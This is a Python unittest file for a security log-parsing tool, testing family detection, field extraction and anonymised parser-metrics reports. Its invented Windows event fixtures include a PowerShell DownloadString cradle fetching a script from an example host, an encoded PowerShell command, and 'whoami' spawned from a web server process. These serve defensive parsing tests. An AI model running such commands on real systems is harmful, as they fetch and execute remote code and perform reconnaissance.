"""Stage 10 (L1-L5): source families detected from the raw, family parsers, parser metrics in the shape report, the
feedback loop and coverage. Every fixture is invented (documentation addresses, example domains)."""
import json
import sys
import tempfile
import time
import unittest
from pathlib import Path

ROOT = Path(__file__).resolve().parents[1]
sys.path.insert(0, str(ROOT))

from voyager import families  # noqa: E402
from voyager.sources.anonymise import anonymised_body  # noqa: E402
from voyager.sources.shape import Profile, detect_format, fields  # noqa: E402
from voyager.sources.store import open_sources, shape_hash  # noqa: E402

FIX = ROOT / "tests" / "fixtures" / "families"
NAMES = {"examplecorp_web", "examplecorp:proxy"}
SENSITIVE = ["jdoe", "asmith", "svc_web", "203.0.113", "198.51.100", "192.0.2.", "corp.example", "example.com",
             "whoami", "w3wp", "mssqlsvc01", "kali", "sqlmap", "shell.php", "deny-temp"]


def events(name):
    text = (FIX / name).read_text(encoding="utf-8")
    raws = text.split("\n%%\n") if "\n%%\n" in text else text.splitlines()
    return [{"_raw": r.strip("\n"), "_time": "2026-12-08T10:00:00Z"} for r in raws if r.strip()]


def profile(name, bound=None):
    p, values = Profile(), set()
    for ev in events(name):
        for _, v in p.add(ev):
            values.add(v)
    d = p.to_dict()
    families.bind(d, bound)
    return d, values


def parsed(name, i=0):
    """The family fields of a fixture's event i, as the family that recognises it reads them."""
    raw = events(name)[i]["_raw"]
    fmt = detect_format(raw)
    for fam in families.FAMILIES:
        f, _src, _unmapped = fam.parse(raw, fmt, fields(raw, fmt))
        if fam.recognised(f):
            return fam.name, f
    return None, {}


class DetectionTest(unittest.TestCase):
    """L1: the family is told from the raw (keys, request lines, Windows renderings), with its score and evidence."""

    def test_each_fixture_detected_as_its_family(self):
        expect = {"http_kv.log": "http", "http_combined.log": "http", "http_iis.log": "http",
                  "win_kv.log": "windows", "win_xml.log": "windows", "win_classic.log": "windows",
                  "firewall.log": "network", "unrelated.log": None}
        for name, fam in expect.items():
            with self.subTest(fixture=name):
                d, _ = profile(name)
                self.assertEqual(d["family"]["name"], fam)
                self.assertEqual(len(d["family"]["scores"]), len(families.FAMILIES))

    def test_unknown_lists_best_scores(self):
        d, _ = profile("unrelated.log")
        scores = d["family"]["scores"]
        self.assertEqual(scores, sorted(scores, key=lambda s: -s[1]))
        self.assertTrue(all(s < families.THRESHOLD for _, s in scores))

    def test_owner_binding_wins(self):
        d, _ = profile("unrelated.log", bound="network")
        self.assertEqual(d["family"]["name"], "network")
        self.assertTrue(d["family"]["bound"])

    def test_bindings_setting_parsed(self):
        self.assertEqual(families.parse_bindings("st-0123456789=http bad st-abcdefabcd=nope st-1111111111=windows"),
                         {"st-0123456789": "http", "st-1111111111": "windows"})


class ParserTest(unittest.TestCase):
    """L2: canonical fields from key aliases, request lines, IIS lines and the Windows renderings."""

    def test_http_key_value(self):
        fam, f = parsed("http_kv.log")
        self.assertEqual(fam, "http")
        self.assertEqual((f["client_ip"], f["method"], f["status"], f["bytes_out"], f["user"]),
                         ("203.0.113.7", "GET", "200", "5120", "jdoe"))
        self.assertEqual(f["user_agent"], "Mozilla/5.0 (Windows NT 10.0)")
        self.assertEqual(f["time"], "2026-12-08T10:00:01Z")

    def test_http_combined_log(self):
        fam, f = parsed("http_combined.log")
        self.assertEqual(fam, "http")
        self.assertEqual((f["client_ip"], f["user"], f["method"], f["uri"], f["status"], f["bytes_out"]),
                         ("198.51.100.23", "asmith", "POST", "/login.php", "302", "512"))
        self.assertEqual((f["referrer"], f["user_agent"]), ("https://app.example.org/", "curl/8.4.0"))
        self.assertEqual(f["time"], "08/Dec/2026:10:00:01 +0000")

    def test_http_iis_line(self):
        _, f = parsed("http_iis.log", 1)
        self.assertEqual((f["method"], f["uri"], f["client_ip"], f["user"], f["status"]),
                         ("POST", "/api/upload.aspx", "203.0.113.10", "CORP\\jdoe", "201"))
        _, f = parsed("http_iis.log", 0)
        self.assertEqual((f["query"], f["time"]), ("id=3", "2026-12-08 10:00:01"))

    def test_windows_key_value(self):
        fam, f = parsed("win_kv.log", 1)
        self.assertEqual(fam, "windows")
        self.assertEqual((f["event_id"], f["computer"], f["subject_account"]), ("4688", "web01.corp.example", "svc_web"))
        self.assertTrue(f["parent_process"].endswith("w3wp.exe"))
        self.assertEqual(f["command_line"], "cmd /c whoami /all")
        _, f = parsed("win_kv.log", 2)
        self.assertEqual((f["service"], f["ticket_encryption"]), ("MSSQLSvc01", "0x17"))

    def test_windows_single_quoted_4688_applocker_and_4104(self):
        """Single-quoted flattened Windows 4688, AppLocker and 4104 events parse completely."""
        ev4688 = (
            "EventID=4688 Channel=Security Computer=ws01.corp.example "
            "SubjectUserName=jdoe SubjectLogonId=0x2f10 NewProcessId=0x44c "
            "NewProcessName='C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe' "
            "CommandLine='\"C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe\" "
            "-NoProfile -EncodedCommand UwB0AGEAcgB0AC0AUAByAG8AYwBlAHMAcwA=' "
            "ParentProcessName='C:\\Windows\\System32\\cmd.exe'"
        )
        fam, f = families.read({"_raw": ev4688})
        self.assertEqual(fam.name, "windows")
        self.assertEqual(f["subject_logon_id"], "0x2f10")
        self.assertEqual(f["new_process_id"], "0x44c")
        self.assertIn("-EncodedCommand UwB0AGEAcgB0AC0AUAByAG8AYwBlAHMAcwA=", f["command_line"])
        self.assertIn(("account", "jdoe", "ran", "process",
                       r"c:\windows\system32\windowspowershell\v1.0\powershell.exe"), fam.facts(f))

        ev_al = (
            "EventID=8007 Channel='Microsoft-Windows-AppLocker/MSI and Script' Computer=ws01.corp.example "
            "PolicyName=SCRIPT RuleName='Block unsigned scripts' TargetProcessId=1100 TargetLogonId=0x2f10 "
            "FileHash=" + ("a" * 64) + " FullFilePath='C:\\Users\\jdoe\\AppData\\Local\\Temp\\run.ps1'"
        )
        fam2, f2 = families.read({"_raw": ev_al})
        self.assertEqual(fam2.name, "windows")
        self.assertEqual(f2["policy_name"], "SCRIPT")
        self.assertEqual(f2["rule_name"], "Block unsigned scripts")
        self.assertEqual(f2["file_path"], r"C:\Users\jdoe\AppData\Local\Temp\run.ps1")
        self.assertEqual(f2["file_hash"], "a" * 64)
        self.assertEqual(f2["target_logon_id"], "0x2f10")

        ev_4104 = (
            "EventID=4104 Channel=Microsoft-Windows-PowerShell/Operational Computer=ws01.corp.example "
            "ScriptBlockId=11111111-2222-3333-4444-555555555555 "
            "ScriptBlockText='(New-Object Net.WebClient).DownloadString('https://cdn.example.com/s.ps1')'"
        )
        fam3, f3 = families.read({"_raw": ev_4104})
        self.assertEqual(fam3.name, "windows")
        self.assertIn("DownloadString('https://cdn.example.com/s.ps1')", f3["script_block"])
        self.assertEqual(f3["script_block_id"], "11111111-2222-3333-4444-555555555555")

    def test_windows_xml(self):
        fam, f = parsed("win_xml.log")
        self.assertEqual(fam, "windows")
        self.assertEqual((f["event_id"], f["subject_account"], f["object"]),
                         ("4662", "svc_web", "CN=jdoe,OU=Staff,DC=corp,DC=example"))

    def test_windows_classic_text(self):
        fam, f = parsed("win_classic.log")
        self.assertEqual(fam, "windows")
        self.assertEqual((f["event_id"], f["computer"], f["logon_type"], f["target_account"], f["subject_account"]),
                         ("4624", "web01.corp.example", "10", "svc_web", "WEB01$"))
        self.assertEqual((f["src_ip"], f["workstation"], f["auth_package"]), ("203.0.113.66", "KALI", "Negotiate"))
        _, f = parsed("win_classic.log", 1)
        self.assertEqual((f["event_id"], f["service"], f["ticket_encryption"], f["target_account"]),
                         ("4769", "MSSQLSvc01", "0x17", "svc_web@CORP.EXAMPLE"))

    def test_network(self):
        fam, f = parsed("firewall.log")
        self.assertEqual(fam, "network")
        self.assertEqual((f["src_ip"], f["dest_ip"], f["dest_port"], f["action"]),
                         ("203.0.113.4", "198.51.100.20", "443", "allow"))
        _, f = parsed("firewall.log", 2)
        self.assertEqual((f["src_ip"], f["dest_port"], f["action"], f["rule"]), ("192.0.2.50", "22", "deny", "r12"))

    def test_facts(self):
        fam = families.get("windows")
        _, f = parsed("win_kv.log", 0)
        facts = fam.facts(f)
        self.assertIn(("account", "jdoe", "logged-on-to", "host", "ws-jdoe.corp.example"), facts)
        self.assertIn(("ip", "198.51.100.5", "logged-on-as", "account", "jdoe"), facts)
        _, f = parsed("win_kv.log", 1)
        self.assertIn(("process", "c:\\windows\\system32\\inetsrv\\w3wp.exe", "started", "process",
                       "c:\\windows\\system32\\cmd.exe"), families.get("windows").facts(f))
        _, f = parsed("http_kv.log")
        self.assertIn(("ip", "203.0.113.7", "requested", "domain", "shop.example.com"), families.get("http").facts(f))


class MetricsReportTest(unittest.TestCase):
    """L3: the report of a family source has parser metrics: counts, shapes and key names only."""

    def body(self, name, bound=None):
        d, values = profile(name, bound)
        return anonymised_body("st-0123456789", d, None, values, NAMES, set()), d

    def test_http_metrics(self):
        body, d = self.body("http_kv.log")
        self.assertIn("### Parser metrics", body)
        self.assertIn("Family: http", body)
        self.assertRegex(body, r"\| client_ip \| 4 \| `<ipv4>` 4 \|")
        self.assertIn("`c_ip` 4", body)
        self.assertIn("Read: 4 recognised, 0 partly, 1 not read", body)
        self.assertIn("Keys not mapped", body)
        self.assertIn("Templates of the events not recognised", body)
        low = body.lower()
        for s in SENSITIVE:
            self.assertNotIn(s, low)

    def test_windows_event_ids_in_clear(self):
        for name in ("win_kv.log", "win_classic.log", "win_xml.log"):
            with self.subTest(fixture=name):
                body, _ = self.body(name)
                self.assertIn("| Event ID | Events |", body)
                low = body.lower()
                for s in SENSITIVE:
                    self.assertNotIn(s, low)
        body, _ = self.body("win_kv.log")
        for eid in ("4624", "4688", "4769", "8004"):
            self.assertIn(f"| {eid} | 1 |", body)
        body, _ = self.body("win_classic.log")
        self.assertIn("text: New Logon / Account Name 1", body)
        self.assertIn("Readings: keys + text: classic sections 2.", body)

    def test_free_section_line_never_in_labels(self):
        """Review: a raw line that looks like a section heading is data; only the parser's own labels are shown."""
        raw = ("EventCode=4624\nComputerName=web01.corp.example\nMessage=x\n\nZorvex Qadrant Zeta77:\n"
               "\tLogon Type:\t3\n\tAccount Name:\tqwertyuser\n")
        p = Profile()
        values = {v for _, v in p.add({"_raw": raw, "_time": "2026-12-08T10:00:00Z"})}
        d = families.bind(p.to_dict(), None)
        body = anonymised_body("st-0123456789", d, None, values, NAMES, set()).lower()
        self.assertIn("text: logon type 1", body)
        self.assertNotIn("zorvex", body)
        self.assertNotIn("zeta77", body)

    def test_odd_key_with_alias_inside_not_clear(self):
        """Review: a key that only normalises to an alias (`Acme-Corp[user]`) follows K2, not the alias rule."""
        evs = [{"_raw": json.dumps({"Zorblax-Corp[user]": f"u{i}", "uri": "/a", "method": "GET"}),
                "_time": "2026-12-08T10:00:00Z"} for i in range(3)]
        p, values = Profile(), set()
        for e in evs:
            values.update(v for _, v in p.add(e))
        d = families.bind(p.to_dict(), None)
        self.assertEqual(d["family"]["name"], "http")
        body = anonymised_body("st-0123456789", d, None, values, NAMES, set()).lower()
        self.assertNotIn("zorblax", body)

    def test_request_line_source_named(self):
        body, _ = self.body("http_combined.log")
        self.assertIn("text: request line", body)

    def test_unknown_has_scores(self):
        body, _ = self.body("unrelated.log")
        self.assertIn("Family: unknown. No family recognised at least half of the events", body)
        self.assertRegex(body, r"Scores: \w+ \d+%, \w+ \d+%, \w+ \d+%")

    def test_parse_time_reported(self):
        body, _ = self.body("http_kv.log")
        self.assertRegex(body, r"Parse time: [\d.]+ ms per 1,000 events")

    def test_metrics_capped_by_stated_count(self):
        p = Profile()
        raw = events("http_combined.log")[0]
        for _ in range(families.MAX_EVENTS + 5):
            p.add(raw)
        d = p.to_dict()
        families.bind(d, None)
        self.assertEqual(d["families"]["http"]["events"], families.MAX_EVENTS)
        body = anonymised_body("st-0123456789", d, None, set(), NAMES, set())
        self.assertIn(f"over the first {families.MAX_EVENTS:,} events", body)

    def test_large_sample_cheap(self):
        """C: a family parse per event must not make profiling much slower (1,000 mixed events)."""
        evs = [e for n in ("http_kv.log", "win_kv.log", "win_classic.log", "firewall.log") for e in events(n)] * 70
        t = time.perf_counter()
        p = Profile()
        for e in evs:
            p.add(e)
        families.bind(p.to_dict(), None)
        self.assertLess(time.perf_counter() - t, 5.0)


class LoopTest(unittest.TestCase):
    """L4: a new family or parser version profiles the source again and changes its shape (a new issue comment)."""

    def test_shape_hash_follows_family_version(self):
        d, _ = profile("http_kv.log")
        h = shape_hash(d)
        d["family"]["version"] += 1
        self.assertNotEqual(h, shape_hash(d))

    def test_stale_family_profiled_again(self):
        with tempfile.TemporaryDirectory() as tmp:
            st = open_sources(Path(tmp))
            try:
                d, _ = profile("http_kv.log")
                ps = st.pseudonym("sourcetype", "examplecorp:proxy")
                st.queue(ps, "sourcetype", "body", shape_hash(d), "pending", "", d, "splunk")
                u, _ = profile("unrelated.log")
                pu = st.pseudonym("sourcetype", "examplecorp:app")
                st.queue(pu, "sourcetype", "body", shape_hash(u), "pending", "", u, "splunk")
                self.assertEqual(st.profiled_since(0, families.versions()), {ps, pu})
                bumped = dict(families.versions(), http=families.versions()["http"] + 1)
                self.assertEqual(st.profiled_since(0, bumped), set())      # http changed: both again
                bumped = dict(families.versions(), windows=families.versions()["windows"] + 1)
                self.assertEqual(st.profiled_since(0, bumped), {ps})       # only the unknown source again
                legacy = json.loads(json.dumps(d))
                del legacy["family"]
                st.queue(ps, "sourcetype", "body", shape_hash(legacy), "pending", "", legacy, "splunk")
                self.assertNotIn(ps, st.profiled_since(0, families.versions()))   # made before families
            finally:
                st.close()


def mapped(tmp, pulls, seed):
    """The entity mapper's store of one investigation (spec R13): pulls {(index, sourcetype): [raw]}, each event
    through the mapper's sink, as a real pull leaves it."""
    from test_drift import H0, write_case
    from test_mapper_stream import stream_copy
    src, inv = Path(tmp, "src"), Path(tmp, "investigations", "case")
    write_case(src, [(seed, "01_x")], {"01_x": [(i, s, H0, len(r)) for (i, s), r in pulls.items()]},
               {"01_x": {k: [(H0 + j, raw) for j, raw in enumerate(r)] for k, r in pulls.items()}})
    inv.mkdir(parents=True)
    stream_copy(src, inv / "entities")
    return inv


class CoverageTest(unittest.TestCase):
    """L5, spec R13: an event a family parser reads counts as parsed in what the entity mapper pulled."""

    def test_family_event_counts_as_parsed(self):
        from voyager.sources import coverage
        seed = "203.0.113.40"
        with tempfile.TemporaryDirectory() as tmp:
            inv = mapped(tmp, {("web", "acme_web"): [events("http_combined.log")[1]["_raw"]],
                               ("app", "acme_widget"): [f"widget {seed} spun"]}, seed)
            (s,) = coverage.mapper_runs(inv / "entities" / "mapper.db")[0][2]
        self.assertEqual(s["parsed_sourcetypes"], {"acme_web": 1})
        self.assertEqual((s["events"], s["parsed"]), (2, 1))

    def test_family_check_failure_does_not_lose_the_pull(self):
        from unittest import mock
        from voyager.sources import coverage
        seed = "203.0.113.40"
        with tempfile.TemporaryDirectory() as tmp, \
                mock.patch.object(families, "read", side_effect=ValueError("bad row")):
            inv = mapped(tmp, {("web", "acme_web"): [events("http_combined.log")[1]["_raw"]]}, seed)
            (s,) = coverage.mapper_runs(inv / "entities" / "mapper.db")[0][2]
        self.assertEqual((s["events"], s["parsed"]), (1, 0))


if __name__ == "__main__":
    unittest.main()
